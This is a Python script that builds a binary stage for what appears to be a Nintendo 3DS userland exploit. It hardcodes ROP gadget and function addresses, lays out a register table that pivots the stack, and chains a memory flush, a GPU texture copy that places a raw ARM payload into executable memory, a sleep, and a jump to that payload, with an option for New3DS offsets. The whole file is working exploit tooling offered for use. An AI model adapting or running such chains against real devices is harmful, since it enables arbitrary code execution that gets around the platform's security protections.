from __future__ import annotations

import argparse
import os
import struct
import sys


# Gadgets / functions
GADGET_POP4 = 0x0019F1C0      # pop {r0, r1, r2, r3, sl, pc}
GADGET_POP_R456 = 0x00103EC0  # pop {r4, r5, r6, pc}
GADGET_POP_R4567 = 0x00105674 # pop {r4, r5, r6, r7, pc}
GADGET_POP_LRPC = 0x0011E5C0  # pop {lr, pc}

FUNC_FLUSH = 0x00177560       # Flush(&gsp_handle, cur_process, va, size)
FUNC_TEXCOPY = 0x001771A8     # QueueTextureCopy(in, out, size, ..., flags)
FUNC_SLEEP = 0x0013DE94       # svc #0x0A ; bx lr

GLOB_GSP_HANDLE = 0x0068FBDC  # *(u32*) = gsp::Gpu handle
CUR_PROCESS_HANDLE = 0xFFFF8001
SLEEP_NS = 0x11EB851E         # 300,647,710 ns (~301 ms)

# Defaults
SECONDARY_PAYLOAD_BASE = 0x30000000 
PAYLOAD_OFF = 0x100
PAYLOAD_SIZE = 0x800
ROP2_SIZE = PAYLOAD_SIZE
PAYLOAD_ADDR = SECONDARY_PAYLOAD_BASE + PAYLOAD_OFF
ROP2_DST_VA = 0x00400000      # final jump target
ROP2_DST_GSP = 0x33E00000

HEADER_LEN = 0x30
CHAIN_OFF = 0x900
ROP2_REGION_SIZE = 0x200


def p32(buf: bytearray, off: int, val: int) -> None:
    struct.pack_into("<I", buf, off, val & 0xFFFFFFFF)


def build_rop2(dst_gsp: int) -> tuple[list[int], int]:
    words = [0] * 129
    k = 8

    # Flush(&GSP_HANDLE, CUR_PROCESS_HANDLE, PAYLOAD_ADDR, ROP2_SIZE)
    words[k] = GADGET_POP4; k += 1
    words[k] = GLOB_GSP_HANDLE; k += 1
    words[k] = CUR_PROCESS_HANDLE; k += 1
    words[k] = PAYLOAD_ADDR; k += 1
    words[k] = ROP2_SIZE; k += 1
    words[k] = 0; k += 1
    words[k] = GADGET_POP_LRPC; k += 1
    words[k] = GADGET_POP_R456; k += 1
    words[k] = FUNC_FLUSH; k += 1
    words[k] = 0; k += 1
    words[k] = 0; k += 1
    words[k] = 0; k += 1

    # QueueTextureCopy(in=PAYLOAD_ADDR, out=dst_gsp, ROP2_SIZE, 0, 0, 0, 0, 8)
    words[k] = GADGET_POP4; k += 1
    words[k] = PAYLOAD_ADDR; k += 1
    words[k] = dst_gsp; k += 1
    words[k] = ROP2_SIZE; k += 1
    words[k] = 0; k += 1
    words[k] = 0; k += 1
    words[k] = GADGET_POP_LRPC; k += 1
    words[k] = GADGET_POP_R4567; k += 1
    words[k] = FUNC_TEXCOPY; k += 1
    words[k] = 0; k += 1          # [sp+0] in_dim hi
    words[k] = 0; k += 1          # [sp+4] out_dim lo
    words[k] = 0; k += 1          # [sp+8] out_dim hi
    words[k] = 8; k += 1          # [sp+12] flags

    # Sleep for SLEEP_NS (~301ms), then jump to ROP2_DST_VA.
    words[k] = GADGET_POP4; k += 1
    words[k] = SLEEP_NS; k += 1
    words[k] = 0; k += 1
    words[k] = 0; k += 1
    words[k] = 0; k += 1
    words[k] = 0; k += 1
    words[k] = GADGET_POP_LRPC; k += 1
    words[k] = ROP2_DST_VA; k += 1
    words[k] = FUNC_SLEEP; k += 1

    return words, k


def load_payload(path: str) -> bytes:
    with open(path, "rb") as f:
        data = f.read()
    if len(data) > PAYLOAD_SIZE:
        raise ValueError(f"payload is larger than 0x{PAYLOAD_SIZE:X}: {len(data):#x}")
    return data.ljust(PAYLOAD_SIZE, b"\x00")


def build_secondary_payload(dst_gsp: int, payload: bytes) -> bytes:
    if len(payload) > PAYLOAD_SIZE:
        raise ValueError("payload too large")

    words, end_k = build_rop2(dst_gsp)

    stack_words = words[9:end_k]
    chain_end = CHAIN_OFF + len(stack_words) * 4
    payload_end = PAYLOAD_OFF + len(payload)
    if CHAIN_OFF < HEADER_LEN:
        raise ValueError("ROP stack overlaps the LDM register table")
    if chain_end > CHAIN_OFF + ROP2_REGION_SIZE:
        raise ValueError("active ROP stack exceeds its 0x200-byte region")
    if CHAIN_OFF < payload_end and PAYLOAD_OFF < chain_end:
        raise ValueError("ROP stack overlaps the ARM payload")

    # Emit only the active ROP stack; omit unused trailing words.
    total = max(HEADER_LEN, chain_end, payload_end)
    b = bytearray(total)


    sp = SECONDARY_PAYLOAD_BASE + CHAIN_OFF
    p32(b, 0x00, 0)            # R0
    p32(b, 0x04, 0)            # R1
    p32(b, 0x08, 0)            # R3
    p32(b, 0x0C, 0)            # R4
    p32(b, 0x10, 0)            # R5
    p32(b, 0x14, 0)            # R6
    p32(b, 0x18, 0)            # R7
    p32(b, 0x1C, 0)            # R8
    p32(b, 0x20, 0)            # R12
    p32(b, 0x24, sp)           # SP
    p32(b, 0x28, 0)            # LR
    p32(b, 0x2C, GADGET_POP4)  # PC

    for i, w in enumerate(stack_words):
        p32(b, CHAIN_OFF + i * 4, w)
    b[PAYLOAD_OFF:PAYLOAD_OFF + len(payload)] = payload
    return bytes(b)

def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", default=None,
                    help="output file (default: secondary-payload.bin)")
    ap.add_argument("--payload", required=True,
                    help="raw ARM payload (up to 0x800 bytes)")
    ap.add_argument("--new3ds", action="store_true",
                    help="use the New3DS VA-to-GSP offset")
    args = ap.parse_args()

    dst_gsp = ROP2_DST_GSP
    if args.new3ds:
        # VA 0x00400000 + image offset 0x27600000 + GSP window 0x10000000
        dst_gsp = ROP2_DST_VA + 0x27600000 + 0x10000000

    payload = load_payload(args.payload)
    data = build_secondary_payload(dst_gsp, payload)

    out = args.out
    if out is None:
        out = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                           "secondary-payload.bin")
    with open(out, "wb") as f:
        f.write(data)

    print(f"  base            : {SECONDARY_PAYLOAD_BASE:08X}")
    print(f"  LDM SP          : {SECONDARY_PAYLOAD_BASE + CHAIN_OFF:08X}")
    print(f"  LDM PC          : {GADGET_POP4:08X}")
    print(f"  chain           : {SECONDARY_PAYLOAD_BASE + CHAIN_OFF:08X}")
    print(f"  ARM payload     : {PAYLOAD_ADDR:08X} ({args.payload})")
    print(f"  payload source  : {PAYLOAD_ADDR:08X} "
          f"(used in place, {ROP2_SIZE:#x} bytes)")
    print(f"  TextureCopy out : {dst_gsp:08X}")
    print(f"  final jump      : {ROP2_DST_VA:08X}")

    return 0


if __name__ == "__main__":
    sys.exit(main())
